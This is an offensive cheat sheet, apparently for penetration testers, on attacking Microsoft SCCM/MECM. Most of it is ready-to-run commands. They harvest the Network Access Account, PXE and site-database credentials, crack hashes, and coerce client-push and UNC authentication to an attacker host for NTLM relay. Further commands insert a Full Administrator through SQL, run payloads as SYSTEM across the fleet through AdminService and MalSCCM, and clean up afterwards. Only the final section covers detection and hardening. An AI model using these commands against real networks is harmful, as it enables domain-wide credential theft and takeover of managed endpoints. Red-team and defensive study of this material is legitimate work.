# SCCM / MECM Attacks

System Center Configuration Manager (SCCM) / Microsoft Endpoint Configuration Manager (MECM) acts as Microsoft's native enterprise management and deployment plane—allowing credential harvesting (NAA, Task Sequences, PXE media, `SC_UserAccount`), NTLM relay site takeovers (`TAKEOVER-1` through `TAKEOVER-9`), and fleet-wide `SYSTEM` execution (`SharpSCCM`, `MalSCCM`, `AdminService`, `CMPivot`).

---

## 1. Architecture & Attack Surface

```text
Central Administration Site (CAS)
└── Primary Site Server (PS)
    ├── Site Database Server (MSSQL)  -> SC_UserAccount DPAPI blobs & RBAC_Admins
    ├── SMS Provider                  -> WMI & REST AdminService (/AdminService/)
    ├── Management Point (MP)         -> Client registration & policies (HTTP/HTTPS)
    ├── Distribution Point (DP)       -> Software shares (SCCMContentLib$) & PXE
    └── SCCM Clients (Endpoints)      -> Poll MP ~60 min; run deployments as SYSTEM
```

| Credential / Role | Where Found | Typical Impact |
|---|---|---|
| **NAA (Network Access Account)** | Client WMI/disk, policy request, PXE | Domain account (often over-privileged / local admin) |
| **Client Push Account** | Coerced during client push | Local admin on all SCCM-managed endpoints |
| **Domain Join Account** | Task Sequences / PXE `.boot.var` | Domain join & AD object permissions |
| **Site Server `$` Account** | Coercion / PXE cert (`ELEVATE-4`) | `sysadmin` on Site DB, member of `SMS Admins` |

---

## 2. Enumeration (Passive LDAP, WMI, SMB & `SCCMHunter`)

```bash
# Passive LDAP discovery & SCCMHunter
python3 sccmhunter.py find -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -dc-ip <DC_IP>
python3 sccmhunter.py smb -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -dc-ip <DC_IP> -save
python3 sccmhunter.py http -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -dc-ip <DC_IP> -mp <MP_HOST>
python3 sccmhunter.py show -all
python3 sccmhunter.py show -siteservers
python3 sccmhunter.py show -mp
python3 sccmhunter.py show -dp

ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=System Management,CN=System,DC=<DOMAIN>,DC=<TLD>' '(objectClass=mSSMSSite)' name mSSMSManagementPoint mSSMSSiteCode
```

```powershell
# Enrolled Windows client WMI discovery & SCCM SPNs
Get-WmiObject -Namespace 'root\ccm' -Class SMS_Authority
Get-WmiObject -Namespace 'root\ccm' -Class SMS_Client | Select-Object AssignedSite
Get-ADComputer -Filter * -Properties ServicePrincipalName | Where-Object { $_.ServicePrincipalName -like '*SMS*' }
```

```cmd
:: SharpSCCM & MalSCCM enumeration
.\SharpSCCM.exe local site-info
.\SharpSCCM.exe get site-info -sms <MP_HOST> -sc <SITE_CODE>
.\SharpSCCM.exe get class-instances SMS_ADMIN
.\SharpSCCM.exe get devices -w "Active=1 and Client=1"
.\SharpSCCM.exe get primary-users -u "<TARGET_USER>"
.\SharpSCCM.exe get collections
.\SharpSCCM.exe get deployments
.\SharpSCCM.exe get site-push-settings -mp <MP_HOST> -sc <SITE_CODE>
MalSCCM.exe locate
MalSCCM.exe inspect /all /server:<PRIMARY_SITE_FQDN>
```

---

## 3. NAA & Task Sequence Credential Harvesting (`CRED-2`..`CRED-5`)

```text
Have local admin on SCCM client?
├─ YES -> SharpSCCM local secrets -m wmi / -m disk, dploot sccm, SharpDPAPI SCCM
└─ NO  -> Rogue computer account (MAQ > 0) or Anonymous DP:
          addcomputer.py -> SharpSCCM get naa / sccmhunter http / SCCMSecrets.py / sccmwtf.py
```

```cmd
:: Method 1: Local WMI / OBJECTS.DATA extraction (requires local admin on client)
.\SharpSCCM.exe local secrets -m wmi
.\SharpSCCM.exe local secrets -m disk
.\SharpSCCM.exe get secrets
.\SharpDPAPI.exe SCCM

:: Method 2: Rogue computer account policy request (requires computer account)
.\SharpSCCM.exe get naa -r <MP_HOST> -u '<FAKE_COMPUTER>$' -p '<PASSWORD>'
.\SharpSCCM.exe get task-sequence -sms <MP_HOST> -dump
```

```bash
# Method 3: Linux DPAPI / rogue client / anonymous DP extraction
dploot sccm -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' <CLIENT_IP>
dploot sccm -u '<USERNAME>' -H '<NT_HASH>' -d '<DOMAIN>' <CLIENT_IP>
python3 SCCMSecrets.py --distribution-point <DP_HOST> --client-name '<FAKE_COMPUTER>.<DOMAIN>' --username '<DOMAIN>\<FAKE_COMPUTER>$' --password '<PASSWORD>' -v
python3 SCCMSecrets.py --distribution-point <DP_HOST> --client-name '<FAKE_COMPUTER>.<DOMAIN>'   # Anonymous DP
python3 sccmwtf.py naa <MP_NETBIOS> '<FAKE_COMPUTER>.<DOMAIN>' -u '<DOMAIN>\<FAKE_COMPUTER>$' -p '<PASSWORD>'
```

---

## 4. PXE Boot Media & Certificate Attacks (`CRED-1` / `ELEVATE-4`)

PXE-enabled Distribution Points serve encrypted `.boot.var` task sequence media over TFTP (`SMSBoot\x64\pxe\variables.dat`). Decrypting it yields OSD local admin passwords, domain-join accounts, NAA credentials, and sometimes a **Site Server PKI PFX (`ELEVATE-4`)**.

```bash
# PXEThief: 1 = DHCP auto-discover, 2 = direct DP, 4 = decrypt (no password), 5 = extract hash, 3 = decrypt with password
python3 pxethief.py 1
python3 pxethief.py 2 <DP_IP>
python3 pxethief.py 4 <BOOT_VAR_FILE>
python3 pxethief.py 5 '<BOOT_VAR_FILE>'
hashcat -m 19850 <HASHES_FILE> <WORDLIST>   # 19850=AES-256, 19800=AES-128, 14000=3DES
python3 pxethief.py 3 '<BOOT_VAR_FILE>' '<PASSWORD>'

# NAA Task Sequence / XML SID conversion helper (locate user-targeted policies)
impacket-lookupsid '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>' | grep '<TARGET_USER>'
python3 sid_to_hex.py '<USER_SID>'

# PXEThiefy alternative
python3 pxethiefy.py explore -i <INTERFACE> -a <DP_FQDN>
python3 pxethiefy.py decrypt -p '<PASSWORD>' -f '<BOOT_VAR_FILE>'

# ELEVATE-4: Authenticate with extracted PFX cert to get Site Server machine hash
certipy auth -pfx '<SMSTS_MEDIA_PFX>' -password '<PFX_PASSWORD>' -dc-ip <DC_IP>
```

```cmd
:: Windows SharpPXE
.\SharpPXE.exe /Server:<DP_FQDN>
```

---

## 5. Client Push Coercion & Hierarchy Takeover (`TAKEOVER-1`..`TAKEOVER-9`)

| Takeover ID | Coercion Source | Relay Target | Requirement |
|---|---|---|---|
| **TAKEOVER-1 / 2** | Primary Site Server | MSSQL / SMB on Site DB | SMB signing off on Site DB |
| **TAKEOVER-3** | Primary Site Server | ADCS HTTP (`ESC8`) | EPA disabled |
| **TAKEOVER-5** | Primary Site Server | `AdminService` (`SMS_Admin`) | Separate SMS Provider |
| **TAKEOVER-6 / 7** | Site Server / CAS | SMB on remote SMS Provider / Passive Site | Separate provider / HA |
| **TAKEOVER-8** | Primary Site Server | LDAP/LDAPS (`WebDAV` HTTP relay) | `WebClient` running |
| **TAKEOVER-9** | SQL Link Crawl | Remote Site DB (`SC_UserAccount` / `RBAC_Admins`) | Privileged SQL link |

```bash
# 1. Start ntlmrelayx (MSSQL SOCKS, AdminService fork, or WebDAV LDAPS RBCD) or Responder (ELEVATE-2/3 hash capture)
impacket-ntlmrelayx -t mssql://<SITE_DB_IP> -smb2support -socks
python3 ntlmrelayx.py -t "https://<SMS_PROVIDER>/AdminService/wmi/SMS_Admin" -smb2support --adminservice --logonname '<NETBIOS>\<USERNAME>' --displayname '<USERNAME>' --objectsid '<USER_SID>'
impacket-ntlmrelayx --no-smb-server --no-wcf-server --no-raw-server -ts -ip 127.0.0.1 -t ldaps://<DC_IP> --http-port 445 --no-da --delegate-access
sudo responder -I <INTERFACE> -wPv
```

```cmd
:: 2. Coerce Site Server Client Push (clean up device artifact afterward: SharpSCCM remove device)
.\SharpSCCM.exe invoke client-push -mp <MP_HOST> -sc <SITE_CODE> -t <ATTACKER_IP>
.\SharpSCCM.exe invoke client-push -mp <MP_HOST> -sc <SITE_CODE> -t <ATTACKER_IP> --as-admin
.\SharpSCCM.exe remove device -i <DEVICE_RESOURCE_ID>
```

```bash
# 3. Low-priv AD System Discovery coercion (ELEVATE-3): addcomputer + dnstool -> wait for passive/discovery push
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
python3 dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -r '<FAKE_COMPUTER>.<DOMAIN>' -d <ATTACKER_IP> --action add <DC_IP>
```

```sql
-- 4. Through proxychains mssqlclient ("<NETBIOS>/<SITE_SERVER>$"@<SITE_DB_IP> -windows-auth), grant Full Admin:
USE CM_<SITE_CODE>;
INSERT INTO RBAC_Admins (AdminSID, LogonName, IsGroup, IsDeleted, CreatedBy, CreatedDate, ModifiedBy, ModifiedDate, SourceSite)
VALUES (<HEX_SID>, '<NETBIOS>\<USERNAME>', 0, 0, '', GETDATE(), '', GETDATE(), '<SITE_CODE>');
SELECT RoleID FROM RBAC_Roles WHERE RoleName = 'Full Administrator';
INSERT INTO RBAC_ExtendedPermissions (AdminID, RoleID, ScopeID, ScopeTypeID)
SELECT AdminID, 'SMS0001AR', 'SMS00ALL', 29 FROM RBAC_Admins WHERE LogonName = '<NETBIOS>\<USERNAME>';
```

---

## 6. Site Database Dump (`CRED-5`), `AdminService`, `CMPivot` & Lateral Movement

### Site Database Credential Extraction (`SC_UserAccount`)

DPAPI blobs in `SC_UserAccount` are encrypted with the **Primary Site Server's** `SYSTEM` DPAPI key—decryption must run on (or use DPAPI keys from) the Site Server.

```sql
SELECT name FROM sys.databases WHERE name LIKE 'CM_%';
USE CM_<SITE_CODE>;
SELECT UserName, Password FROM SC_UserAccount;
SELECT UserName, Password FROM vSMS_SC_UserAccount;
SELECT LogonName, RoleName FROM v_SecuredScopePermission;
```

```cmd
:: Query and decrypt on the Site Server
SQLRecon.exe /auth:WinToken /host:<SITE_DB_HOST> /database:CM_<SITE_CODE> /module:query /command:"SELECT UserName, Password FROM SC_UserAccount"
SQLRecon.exe /auth:WinToken /host:localhost /database:CM_<SITE_CODE> /module:sDecryptCredentials
sccmdecryptpoc.exe <HEX_CRED_BLOB>
mimikatz.exe "misc::sccm /connectionstring:\"DRIVER={SQL Server};Trusted=true;DATABASE=CM_<SITE_CODE>;SERVER=<SITE_DB_HOST>\"" exit
```

```powershell
Import-Module .\PowerUpSQL.ps1
Get-SQLQuery -Instance '<SITE_DB_HOST>' -Query 'SELECT UserName, Password FROM CM_<SITE_CODE>.dbo.SC_UserAccount'
```

```bash
python3 sccmhunter.py dpapi -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -target <SITE_SERVER_IP> -dc-ip <DC_IP>
python3 SystemDPAPIdump.py -creds -sccm '<DOMAIN>/<USERNAME>:<PASSWORD>@<SITE_SERVER_FQDN>'
```

### `AdminService` REST API, `CMPivot` & Fleet Execution

```bash
# AdminService REST enumeration & interactive sccmhunter console
curl -k -u '<NETBIOS>\<USERNAME>:<PASSWORD>' "https://<SMS_PROVIDER>/AdminService/wmi/SMS_Admin" | python3 -m json.tool
curl -k -s -X POST "https://<SMS_PROVIDER>/AdminService/v1.0/Device(<RESOURCE_ID>)/AdminService.RunScript" \
  -u '<NETBIOS>\<USERNAME>:<PASSWORD>' -H 'Content-Type: application/json' \
  -d '{"ScriptGuid":"<GUID>","ScriptName":"WindowsUpdate","ScriptBody":"<BASE64_PS1>"}'
python3 sccmhunter.py admin -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -dc-ip <DC_IP> -sms <SITE_SERVER>
```

```cmd
:: SharpSCCM fleet RCE & CMPivot queries (COERCE-2 UNC coercion via cmquery)
.\SharpSCCM.exe exec -rid <RESOURCE_ID> -r \\<DP_HOST>\SCCMContentLib$\<PAYLOAD>.exe
.\SharpSCCM.exe exec -sms <MP_HOST> -sc <SITE_CODE> -n "All Domain Controllers" -p "<COMMAND>"
.\SharpSCCM.exe invoke cmquery -mp <MP_HOST> -sc <SITE_CODE> -q "LoggedOnUser" -cid SMS00001
.\SharpSCCM.exe invoke cmquery -mp <MP_HOST> -sc <SITE_CODE> -q "Administrators" -cid SMS00001
.\SharpSCCM.exe invoke cmquery -mp <MP_HOST> -sc <SITE_CODE> -q "File(\"\\<ATTACKER_IP>\share\test.txt\")" -cid SMS00001

:: MalSCCM full deployment & cleanup
MalSCCM.exe group /create /groupname:<GROUP_NAME> /server:<PRIMARY_SITE_FQDN>
MalSCCM.exe group /adddevice /groupname:<GROUP_NAME> /devicename:<TARGET_HOST> /server:<PRIMARY_SITE_FQDN>
MalSCCM.exe app /create /name:<APP_NAME> /uncpath:"\\<DP_HOST>\SCCMContentLib$\<PAYLOAD>.exe" /server:<PRIMARY_SITE_FQDN>
MalSCCM.exe app /deploy /name:<APP_NAME> /groupname:<GROUP_NAME> /assignmentname:<ASSIGNMENT> /server:<PRIMARY_SITE_FQDN>
MalSCCM.exe checkin /groupname:<GROUP_NAME> /server:<PRIMARY_SITE_FQDN>
MalSCCM.exe app /cleanup /name:<APP_NAME> /groupname:<GROUP_NAME> /assignmentname:<ASSIGNMENT> /server:<PRIMARY_SITE_FQDN>
MalSCCM.exe group /delete /groupname:<GROUP_NAME> /server:<PRIMARY_SITE_FQDN>
```

---

## 7. Notable CVEs, Detection & Hardening

- **`CVE-2024-43468` (CVSS 9.8, patched Oct 2024):** Unauthenticated SQL injection in the SCCM Management Point leading to `SYSTEM` SQL execution on the Site DB and `RBAC_Admins` takeover.
- **`CVE-2026-47301` (Patched July 14, 2026):** Broken RBAC authorization in the `AdminService` chunked upload endpoint (`SMS_ConsoleExtensionData/Upload`) chained with CabSlip path traversal (`adsource.dll` load as `SYSTEM`). Monitor `AdminService.log` for `DirectoryNotFoundException` + `HTTP 500` or unexpected `SMS_ConsoleExtensionData` uploads, and restrict AdminService (`443`) access.
- **Detection & Mitigations:** Monitor AD Event `1644` (bulk LDAP queries), non-SYSTEM reads of `root\ccm` / `OBJECTS.DATA`, anomalous `TFTP`/DHCP PXE traffic, spurious client-push device entries, `RBAC_Admins` / `SC_UserAccount` SQL queries, and `CcmExec` child processes (`T1072`). Apply `KB15599094`, disable NTLM fallback in client push, replace NAA with Enhanced HTTP/HTTPS PKI, enforce SMB/LDAP signing + EPA, set `MAQ = 0`, and restrict `WebClient`.
